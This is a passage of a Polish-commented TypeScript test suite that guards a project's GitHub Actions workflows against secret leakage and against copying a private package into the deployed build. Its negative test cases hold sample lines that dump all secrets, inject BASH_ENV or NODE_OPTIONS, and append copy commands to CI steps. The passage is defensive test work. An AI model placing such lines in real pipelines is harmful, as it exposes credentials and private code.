    if (dostepDynamiczny(s)) bledy.push(`${nazwa}: dynamiczny dostęp do secrets`);
    return bledy;
  });
}

describe('MIX-4091: workflow inne niż ci.yml nie dostają klucza', () => {
  const zKrokiem = (...linie: string[]) =>
    [
      'on: workflow_dispatch',
      'jobs:',
      '  x:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      ...linie,
    ].join('\n');

  it('prawdziwe pliki repo: zero naruszeń', () => {
    expect(naruszeniaInnychWorkflow(inneWorkflow())).toEqual([]);
  });

  it('czytane są wszystkie *.yml i *.yaml poza ci.yml', () => {
    const katalog = fs.mkdtempSync(path.join(os.tmpdir(), 'wf-'));
    for (const n of ['ci.yml', 'CI.YML', 'a.yml', 'b.yaml', 'C.YML', 'd.md'])
      fs.writeFileSync(path.join(katalog, n), 'on: push');
    const nazwy = Object.keys(inneWorkflow(katalog)).sort();
    fs.rmSync(katalog, { recursive: true, force: true });
    expect(nazwy).toEqual(['C.YML', 'CI.YML', 'a.yml', 'b.yaml']);
  });

  it('bliźniak: inny sekret po nazwie i klucz tylko w komentarzu przechodzą', () => {
    const zrodlo = zKrokiem(
      `      # ${KLUCZ}, toJSON(secrets)`,
      '      - run: echo ${{ secrets.INNY }}',
    );
    expect(naruszeniaInnychWorkflow({ 'x.yml': zrodlo })).toEqual([]);
  });

  it('bliźniak: inny sekret po nazwie przechodzi także po nowej linii i tabulatorze', () => {
    const zrodlo = zKrokiem(
      '      - run: "echo ${{\\nsecrets.INNY }} ${{\\tsecrets.INNY }} ${{ secrets\\n.INNY }}"',
    );
    expect(naruszeniaInnychWorkflow({ 'x.yml': zrodlo })).toEqual([]);
  });

  // Ucieczki w napisie YAML w cudzysłowie dają w wartości prawdziwy znak sterujący.
  it.each(['\\n', '\\t', '\\r', '\\r\\n', '\\b', '\\f', '\\v'])(
    'psute: toJSON(secrets) po znaku %s',
    (znak) => {
      const zrodlo = zKrokiem(`      - run: "echo \${{ toJSON(${znak}secrets) }}"`);
      expect(naruszeniaInnychWorkflow({ 'x.yml': zrodlo })).toEqual([
        'x.yml: dynamiczny dostęp do secrets',
      ]);
    },
  );

  it.each<[string, string, string]>([
    [
      'klucz w env kroku',
      zKrokiem('      - run: x', '        env:', `          K: \${{ secrets.${KLUCZ} }}`),
      'klucz poza ci.yml',
    ],
    ['klucz małymi literami', zKrokiem(`      - run: echo ${KLUCZ.toLowerCase()}`), 'klucz poza'],
    ['toJSON(secrets)', zKrokiem('      - run: echo ${{ toJSON(secrets) }}'), 'dynamiczny dostęp'],
    ['secrets[...]', zKrokiem("      - run: echo ${{ secrets['X'] }}"), 'dynamiczny dostęp'],
    [
      'secrets: inherit',
      'on: push\njobs:\n  x:\n    uses: a/b/.github/workflows/c.yml@v1\n    secrets: inherit',
      'dynamiczny dostęp',
    ],
    ['nieparsowalny YAML', 'jobs: [', 'nieparsowalny YAML'],
    [
      'secrets po słowie i nowej linii',
      zKrokiem('      - run: "x\\nsecrets"'),
      'dynamiczny dostęp',
    ],
    [
      'toJSON(secrets) złamane w bloku',
      zKrokiem(
        '      - env:',
        '          X: |',
        '            ${{ toJSON(',
        '            secrets) }}',
      ),
      'dynamiczny dostęp',
    ],
  ])('psute: %s', (_n, zrodlo, komunikat) => {
    expect(naruszeniaInnychWorkflow({ 'x.yml': zrodlo }).join('\n')).toMatch(`x.yml: ${komunikat}`);
  });
});

describe('MIX-4091: secrets po nowej linii i tabulatorze w regułach ci.yml', () => {
  const obcy = '${{\nsecrets.INNY }}';
  const krokCi = (w: Workflow, run: string) => w.jobs.ci.steps.push({ run });
  const alarm = (w: Workflow) => w.jobs[JOB_SMOKE].steps[w.jobs[JOB_SMOKE].steps.length - 1];

  it.each<[string, (w: Workflow) => unknown, (w: Workflow) => string[], string]>([
    [
      'obcy sekret w jobie po nowej linii',
      (w) => krokCi(w, obcy),
      naruszeniaSekretow,
      'job „ci”: sekret INNY spoza listy',
    ],
    [
      'obcy sekret w jobie po tabulatorze',
      (w) => krokCi(w, '${{\tsecrets.INNY }}'),
      naruszeniaSekretow,
      'job „ci”: sekret INNY spoza listy',
    ],
    [
      'toJSON(secrets) w jobie po nowej linii',
      (w) => krokCi(w, '${{ toJSON(\nsecrets) }}'),
      naruszeniaSekretow,
      'job „ci”: dynamiczny dostęp do secrets',
    ],
    [
      'sekret poza jobem po nowej linii',
      (w) => (w.env = { ...w.env, X: obcy }),
      naruszeniaSekretow,
      'workflow: sekret poza jobem',
    ],
    [
      'sekret na poziomie joba testu dymnego',
      (w) => (w.jobs[JOB_SMOKE].env = { X: obcy }),
      naruszeniaSmoke,
      'job testu dymnego: sekret na poziomie joba',
    ],
    [
      'alarm z sekretem po nowej linii',
      (w) => (alarm(w).env = { ...alarm(w).env, X: obcy }),
      naruszeniaSmoke,
      'job testu dymnego: alarm z sekretem',
    ],
  ])('psute: %s', (_n, zepsuj, reguly, komunikat) => {
    const w = wczytaj();
    zepsuj(w);
    expect(reguly(w)).toContain(komunikat);
  });
});

/**
 * MIX-4091 (allowlista, fail-closed): cały job ci, bo późniejszy krok mógłby skopiować pliki
 * prywatnego pakietu do dist. Kroki porównane bez `name`; w kroku budowy wartości env sprawdzają
 * reguły przełączników i sekretów, tu tylko dozwolone nazwy zmiennych.
 */
const RUN_BUILD = 'npm run build';
/** MIX-4294: strażnik promptu i fraz czatu na zbudowanym dist; bez MM_CZAT_DIST nic nie czyta. */
const STRAZNIK_DIST = {
  env: { MM_CZAT_DIST: 'dist' },
  run: 'npx --no-install vitest run tests/asystent/dist.test.ts',
};
const PRZEKAZANIE_DIST = (cel: string) => ({
  if: `steps.target.outputs.target == '${cel}'`,
  uses: 'actions/upload-artifact@v7',
  with: {
    name: cel === 'prod' ? ARTEFAKT : ARTEFAKT_PREVIEW,
    path: 'dist',
    'include-hidden-files': true,
    'if-no-files-found': 'error',
    'retention-days': 7,
  },
});
const KROKI_CI: Record<string, unknown>[] = [
  ...POCZATEK_CI,
  { run: 'npm run lint' },
  { run: 'npx tsc --noEmit -p tsconfig.json' },
  { run: 'npx tsc --noEmit -p functions/tsconfig.json' },
  { run: 'npm run test -- --run' },
  { run: RUN_BUILD },
  STRAZNIK_DIST,
  { run: 'npm run audit:llms' },
  { run: 'npm run audit:proportions' },
  { run: 'npm run audit:health', 'continue-on-error': true },
  PRZEKAZANIE_DIST('prod'),
  PRZEKAZANIE_DIST('preview'),
];
/** Zmienne kroku budowy poza VITE_MM_* (inne, np. BASH_ENV i NODE_OPTIONS = naruszenie). */
const ENV_BUDOWY_INNE = [
  'MM_DEPLOY_TARGET',
  'PRERENDER_CONCURRENCY',
  'PUPPETEER_SKIP_CHROMIUM_DOWNLOAD',
  'VITE_RELEASE',
  'VITE_SANITY_DATASET',
  'VITE_SANITY_PROJECT_ID',
  'VITE_STRIPE_PUBLISHABLE_KEY',
  'VITE_TURNSTILE_SITE_KEY',
];
const KLUCZE_JOBA_CI = ['name', 'outputs', 'permissions', 'runs-on', 'steps', 'timeout-minutes'];

function naruszeniaJobaCi(w: Workflow): string[] {
  const bledy: string[] = [];
  // `defaults` i env workflow działają też na kroki joba (np. shell albo NODE_OPTIONS).
  if ('defaults' in w) bledy.push('job ci: workflow ma defaults');
  const envWorkflow = Object.keys(w.env ?? {}).join();
  if (envWorkflow !== 'NODE_VERSION') bledy.push(`job ci: env workflow: ${envWorkflow}`);
  const z = w.jobs.ci;
  const klucze = Object.keys(z).sort();
  if (kanon(klucze) !== kanon(KLUCZE_JOBA_CI))
    bledy.push(`job ci: klucze joba inne niż allowlista (${klucze.join(', ')})`);
  const n = Math.max(z.steps.length, KROKI_CI.length);
  for (let j = 0; j < n; j++) {
    const k = z.steps[j];
    let tresc = k && trescKroku(k);
    if (tresc && KROKI_CI[j]?.run === RUN_BUILD) {
      const { env, ...bezEnv } = tresc;
      tresc = bezEnv;
      for (const nazwa of Object.keys(env ?? {}))
        if (!/^VITE_MM_[A-Z0-9_]+$/.test(nazwa) && !ENV_BUDOWY_INNE.includes(nazwa))
          bledy.push(`job ci: env budowy spoza listy: ${nazwa}`);
    }
    if (!tresc || kanon(tresc) !== kanon(KROKI_CI[j]))
      bledy.push(`job ci: treść kroku ${j} inna niż allowlista`);
  }
  return bledy;
}

/** Skrypty npm tworzą dist (prebuild, build): żaden nie sięga do node_modules ani do pakietu. */
const naruszeniaSkryptow = (skrypty: Record<string, string>): string[] =>
  Object.entries(skrypty)
    .filter(([, s]) => /node_modules|asystent/i.test(s))
    .map(([n]) => `skrypt ${n}: sięga do node_modules albo pakietu asystent`);

describe('MIX-4091: pliki prywatnego pakietu nie trafiają do dist (job ci i skrypty npm)', () => {
  const ci = (w: Workflow) => w.jobs.ci as Record<string, unknown>;
  const krok = (w: Workflow, run: string) =>
    krokiCi(w).find((k) => k.run === run) as Record<string, unknown>;
  const tresc = (j: number) => `job ci: treść kroku ${j} inna`;

  it('prawdziwy ci.yml: zero naruszeń joba ci', () => {
    expect(naruszeniaJobaCi(wczytaj())).toEqual([]);
  });

  it('bliźniak: inna nazwa kroku i nowa zmienna VITE_MM_* w buildzie przechodzą', () => {
    const w = kopia();
    krokiCi(w)[8].name = 'Lint';
    zmienneBuildu(w).VITE_MM_NOWA = '1';
    expect(naruszeniaJobaCi(w)).toEqual([]);
  });

  it.each<[string, (w: Workflow) => unknown, string]>([
    [
      'kopia pakietu po budowie',
      (w) => wstawPoBuildzie(w, { run: 'cp -r node_modules/asystent-rdzen dist/' }),
      tresc(13),
    ],
    ['krok dopisany na końcu', (w) => krokiCi(w).push({ run: 'echo x' }), tresc(19)],
    ['usunięty ostatni krok', (w) => krokiCi(w).pop(), tresc(18)],
    ['dopisek w lint', (w) => (krok(w, 'npm run lint').run += ' && cp -r a dist'), tresc(8)],
    ['shell na budowie', (w) => (krok(w, RUN_BUILD).shell = 'bash {0}'), tresc(12)],
    ['BASH_ENV w buildzie', (w) => (zmienneBuildu(w).BASH_ENV = 'x'), 'spoza listy: BASH_ENV'],
    ['NODE_OPTIONS w buildzie', (w) => (zmienneBuildu(w).NODE_OPTIONS = 'x'), ': NODE_OPTIONS'],
    ['env na lint', (w) => (krok(w, 'npm run lint').env = { BASH_ENV: 'x' }), tresc(8)],
    ['continue-on-error joba', (w) => (ci(w)['continue-on-error'] = true), 'klucze joba'],
    ['env joba', (w) => (ci(w).env = { NODE_OPTIONS: 'x' }), 'klucze joba'],
    ['defaults joba', (w) => (ci(w).defaults = { run: { shell: 'x' } }), 'klucze joba'],
    ['container joba', (w) => (ci(w).container = 'node:22'), 'klucze joba'],
    ['defaults workflow', (w) => Object.assign(w, { defaults: {} }), 'workflow ma defaults'],
    ['env workflow', (w) => (w.env!.NODE_OPTIONS = 'x'), 'env workflow'],
  ])('psute: %s', (_n, zepsuj, komunikat) => {
    const w = kopia();
    zepsuj(w);
    expect(naruszeniaJobaCi(w).join('\n')).toMatch(komunikat);
  });

  it('package.json: skrypty nie sięgają do node_modules ani asystenta (z bliźniakiem)', () => {
    const { scripts } = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8')) as {
      scripts: Record<string, string>;
    };
    expect(Object.keys(scripts).length).toBeGreaterThan(5);
    expect(naruszeniaSkryptow(scripts)).toEqual([]);
    expect(naruszeniaSkryptow({ build: 'vite build && node scripts/a.mjs' })).toEqual([]);
  });

  it.each([
    ['postbuild', 'cp -r node_modules/x dist/'],
    ['prebuild', 'cp -r NODE_MODULES/x public/'],
    ['build', 'vite build && node kopiuj-asystent.js'],
  ])('psute: skrypt %s', (nazwa, polecenie) => {
    expect(naruszeniaSkryptow({ [nazwa]: polecenie })).toEqual([
      `skrypt ${nazwa}: sięga do node_modules albo pakietu asystent`,
    ]);
  });
});

describe('MIX-4294: strażnik plików czatu na zbudowanym dist', () => {
  const jestStraznikiem = (k: Krok) => (k.run ?? '').includes('tests/asystent/dist.test.ts');
  const indeks = (w: Workflow) => krokiCi(w).findIndex(jestStraznikiem);
  const krok = (w: Workflow) => krokiCi(w)[indeks(w)] as Record<string, unknown>;
  const wyjmij = (w: Workflow) => krokiCi(w).splice(indeks(w), 1)[0];

  it('prawdziwy ci.yml: jeden krok, zaraz po budowie, przed oboma przekazaniami dist', () => {
    const w = wczytaj();
    const kroki = krokiCi(w);
    expect(kroki.filter(jestStraznikiem)).toHaveLength(1);
    expect(indeks(w)).toBe(kroki.indexOf(krokBuild(w)) + 1);
    expect(trescKroku(kroki[indeks(w)])).toEqual(STRAZNIK_DIST);
    expect(indeks(w)).toBeLessThan(kroki.indexOf(artefaktProd(w)!));
    expect(indeks(w)).toBeLessThan(kroki.indexOf(artefaktPreview(w)!));
  });

  it('bliźniak: inna nazwa kroku przechodzi', () => {
    const w = kopia();
    krok(w).name = 'Czat';
    expect(naruszeniaJobaCi(w)).toEqual([]);
  });

  it.each<[string, (w: Workflow) => unknown, number]>([
    ['krok usunięty', (w) => wyjmij(w), 13],
    ['drugi taki sam krok', (w) => wstawPoBuildzie(w, structuredClone(krokiCi(w)[indeks(w)])), 14],
    ['przed budową', (w) => wstawPrzedBuildem(w, wyjmij(w)), 12],
    ['po przekazaniu dist', (w) => krokiCi(w).push(wyjmij(w)), 13],
    ['continue-on-error', (w) => (krok(w)['continue-on-error'] = true), 13],
    ['warunek if', (w) => (krok(w).if = IF_PREVIEW), 13],
    ['bez env', (w) => delete krok(w).env, 13],
    ['pusty MM_CZAT_DIST', (w) => (krok(w).env = { MM_CZAT_DIST: '' }), 13],
    ['inny katalog', (w) => (krok(w).env = { MM_CZAT_DIST: 'public' }), 13],
    ['inna nazwa zmiennej', (w) => (krok(w).env = { MM_CZAT_DIR: 'dist' }), 13],
    ['dodatkowe env', (w) => (krok(w).env = { ...STRAZNIK_DIST.env, NODE_OPTIONS: 'x' }), 13],
    ['dopisek || true', (w) => (krok(w).run += ' || true'), 13],
    [
      'npx bez --no-install',
      (w) => (krok(w).run = 'npx vitest run tests/asystent/dist.test.ts'),
      13,
    ],
    ['inny plik testów', (w) => (krok(w).run = 'npx --no-install vitest run tests/asystent'), 13],
    ['filtr testów', (w) => (krok(w).run += ' -t czysta'), 13],
    ['shell', (w) => (krok(w).shell = 'bash {0}'), 13],
    ['working-directory', (w) => (krok(w)['working-directory'] = 'public'), 13],
  ])('psute: %s', (_n, zepsuj, j) => {
    const w = kopia();
    zepsuj(w);
    expect(naruszeniaJobaCi(w)).toContain(`job ci: treść kroku ${j} inna niż allowlista`);
  });
});

/**
 * MIX-4091: `npm run build` wykonuje też pliki budowy (konfiguracja Vite, prerender, scripts/), które
 * mogłyby skopiować pakiet do dist bez zmiany ci.yml i package.json. Żaden nie wymienia jego nazwy.
 * Widżet czatu (`asystent-rdzen/widzet`) trafia do dist celowo, przez import w components/.
 */
const plikiBudowy = (katalog = root): Record<string, string> => {
  const nazwy = fs.readdirSync(katalog);
  const skrypty = fs
    .readdirSync(path.join(katalog, 'scripts'), { recursive: true, encoding: 'utf8' })
    .map((n) => path.join('scripts', n));
  return Object.fromEntries(
    [...nazwy, ...skrypty]
      .filter((n) => /\.[cm]?[jt]s$/i.test(n))
      .map((n) => [n, fs.readFileSync(path.join(katalog, n), 'utf8')]),
  );
};
const naruszeniaPlikowBudowy = (pliki: Record<string, string>): string[] =>
  Object.entries(pliki)
    .filter(([, s]) => /asystent-rdzen/i.test(s))
    .map(([n]) => `plik budowy ${n}: wymienia pakiet asystent-rdzen`);

describe('MIX-4091: pliki budowy nie sięgają po prywatny pakiet', () => {
  it('prawdziwe pliki repo: zero naruszeń, lista obejmuje konfigurację, prerender i scripts/', () => {
    const pliki = plikiBudowy();
    for (const n of [
      'vite.config.ts',
      'prerender.js',
      path.join('scripts', 'check-szkice-dist.mjs'),
      path.join('scripts', 'lib', 'szkiceDist.mjs'),
    ])
      expect(Object.keys(pliki)).toContain(n);
    expect(naruszeniaPlikowBudowy(pliki)).toEqual([]);
  });

  it('czytane są pliki z katalogu głównego i z podkatalogów scripts/', () => {
    const katalog = fs.mkdtempSync(path.join(os.tmpdir(), 'budowa-'));
    fs.mkdirSync(path.join(katalog, 'scripts', 'lib'), { recursive: true });
    for (const n of ['vite.config.js', 'a.d.md', 'scripts/b.mjs', 'scripts/lib/c.cjs'])
      fs.writeFileSync(path.join(katalog, n), '1');
    const nazwy = Object.keys(plikiBudowy(katalog)).sort();
    fs.rmSync(katalog, { recursive: true, force: true });
    expect(nazwy).toEqual(
      ['scripts/b.mjs', 'scripts/lib/c.cjs', 'vite.config.js'].map((n) => path.normalize(n)),
    );
  });

  it('bliźniak: katalog czatu w repo to nie pakiet', () => {
    const zrodlo = "import '@/components/features/asystent/uruchom';";
    expect(naruszeniaPlikowBudowy({ 'vite.config.ts': zrodlo })).toEqual([]);
  });

  it.each([
    ['vite.config.ts', "fs.cpSync('node_modules/asystent-rdzen', 'dist/x', { recursive: true })"],
    ['scripts/apply-cennik-build.mjs', "cp('node_modules/ASYSTENT-RDZEN/src', 'dist/src')"],
  ])('psute: %s kopiuje pakiet', (nazwa, zrodlo) => {
    expect(naruszeniaPlikowBudowy({ [nazwa]: zrodlo })).toEqual([
      `plik budowy ${nazwa}: wymienia pakiet asystent-rdzen`,
    ]);
  });
});

/**
 * MIX-4091 (allowlista, fail-closed): joby wdrożenia mają dist i node_modules tuż przed wgraniem,
 * więc dopisek w dowolnym kroku mógłby wgrać prywatny pakiet. Kroki porównane w całości bez `name`.
 */
const KLUCZE_JOBA_WDROZENIA =
  'environment,if,name,needs,permissions,runs-on,steps,timeout-minutes'.split(',');
const RUN_COMMIT = (galaz: string) =>
  `SHORT_SHA=$(echo "\${{ github.sha }}" | cut -c1-7)\necho "msg=CI deploy $SHORT_SHA (${galaz})" >> $GITHUB_OUTPUT\n`;
const WGRANIE = (sekret: string, command: string) => ({
  uses: 'cloudflare/wrangler-action@v4',
  with: { apiToken: API_TOKEN(sekret), accountId: ACCOUNT_ID, wranglerVersion: '4', command },
});
const TOKEN = (env: string, sekret: string) => ({
  id: 'token',
  env: { CF_TOKEN: API_TOKEN(sekret) },
  run: RUN_TOKEN(env, sekret),
});
const TURNSTILE = (sekret: string, cel: string) => ({
  env: { CF_API_TOKEN: API_TOKEN(sekret), CF_ACCOUNT_ID: ACCOUNT_ID },
  run: `bash scripts/ci-turnstile-deploy.sh ${cel}`,
});
const CHECKOUT = { uses: 'actions/checkout@v7' };
const POBRANIE_DIST = (name: string) => ({
  uses: 'actions/download-artifact@v8',
  with: { name, path: 'dist' },
});
const INSTALACJA = [
  { uses: 'actions/setup-node@v7', with: POCZATEK_CI[3].with },
  { env: ENV_KLUCZA, run: KROK_KLUCZA.run },
  { run: RUN_WRANGLER },
];
const JOBY_WDROZENIA: Record<string, { klucze: string[]; kroki: unknown[] }> = {
  [JOB_PREVIEW]: {
    klucze: [...KLUCZE_JOBA_WDROZENIA, 'outputs'],
    kroki: [
      CHECKOUT,
      POBRANIE_DIST(ARTEFAKT_PREVIEW),
      ...INSTALACJA,
      TOKEN('preview', SEKRET_PREVIEW),
      { id: 'commit_dev', run: RUN_COMMIT('dev') },
      TURNSTILE(SEKRET_PREVIEW, 'preview dev'),
      { id: 'deploy', ...WGRANIE(SEKRET_PREVIEW, KOMENDA_DEV) },
    ],
  },
  [JOB_PROD]: {
    klucze: KLUCZE_JOBA_WDROZENIA,
    kroki: [
      CHECKOUT,
      POBRANIE_DIST(ARTEFAKT),
      { run: RUN_ENV_GUARD, env: { GITHUB_TOKEN: '${{ github.token }}' } },
      ...INSTALACJA,
      { run: RUN_GUARD },
      { id: 'commit', run: RUN_COMMIT('main') },
      TOKEN('production', SEKRET_PROD),
      TURNSTILE(SEKRET_PROD, 'prod main'),
      WGRANIE(SEKRET_PROD, KOMENDA_MAIN),
    ],
  },
};

function naruszeniaJobowWdrozen(w: Workflow): string[] {
  const bledy: string[] = [];
  for (const [id, wzor] of Object.entries(JOBY_WDROZENIA)) {
    const z: Zadanie = w.jobs[id] ?? { steps: [] };
    const klucze = Object.keys(z).sort();
    if (kanon(klucze) !== kanon([...wzor.klucze].sort()))
      bledy.push(`job ${id}: klucze joba inne niż allowlista (${klucze.join(', ')})`);
    const n = Math.max(z.steps.length, wzor.kroki.length);
    for (let j = 0; j < n; j++)
      if (kanon(trescKroku(z.steps[j])) !== kanon(wzor.kroki[j]))
        bledy.push(`job ${id}: treść kroku ${j} inna niż allowlista`);
  }
  return bledy;
}

describe('MIX-4091: pliki prywatnego pakietu nie trafiają do dist (joby wdrożenia)', () => {
  const job = (w: Workflow, id: string) => w.jobs[id] as Record<string, unknown>;
  const krok = (w: Workflow, id: string, krokId: string) =>
    w.jobs[id].steps.find((k) => k.id === krokId)!;
  const KOPIA = 'cp -r node_modules/asystent-rdzen dist/x\n';

  it('prawdziwy ci.yml przechodzi, także z inną nazwą kroku', () => {
    const w = kopia();
    expect(naruszeniaJobowWdrozen(w)).toEqual([]);
    krokiPreview(w)[0].name = 'Kod';
    expect(naruszeniaJobowWdrozen(w)).toEqual([]);
  });

  it.each<[string, (w: Workflow) => unknown, string]>([
    [
      'kopia pakietu w commit_dev',
      (w) => (krok(w, JOB_PREVIEW, 'commit_dev').run += KOPIA),
      'job deploy-preview: treść kroku 6 inna',
    ],
    [
      'kopia pakietu w commit',
      (w) => (krok(w, JOB_PROD, 'commit').run += KOPIA),
      'job deploy-prod: treść kroku 7 inna',
    ],
    [
      'dodatkowe env kroku',
      (w) => (krok(w, JOB_PREVIEW, 'commit_dev').env = { BASH_ENV: 'x' }),
      'job deploy-preview: treść kroku 6 inna',
    ],
    ['env joba', (w) => (job(w, JOB_PREVIEW).env = { BASH_ENV: 'x' }), 'deploy-preview: klucze'],
    ['krok na końcu', (w) => krokiProd(w).push({ run: 'echo x' }), 'deploy-prod: treść kroku 11'],
    ['usunięty ostatni krok', (w) => krokiPreview(w).pop(), 'deploy-preview: treść kroku 8'],
    ['brak joba', (w) => delete (w.jobs as Partial<Workflow['jobs']>)[JOB_PROD], 'prod: klucze'],
  ])('psute: %s', (_n, zepsuj, komunikat) => {
    const w = kopia();
    zepsuj(w);
    expect(naruszeniaJobowWdrozen(w).join('\n')).toMatch(komunikat);
  });
});
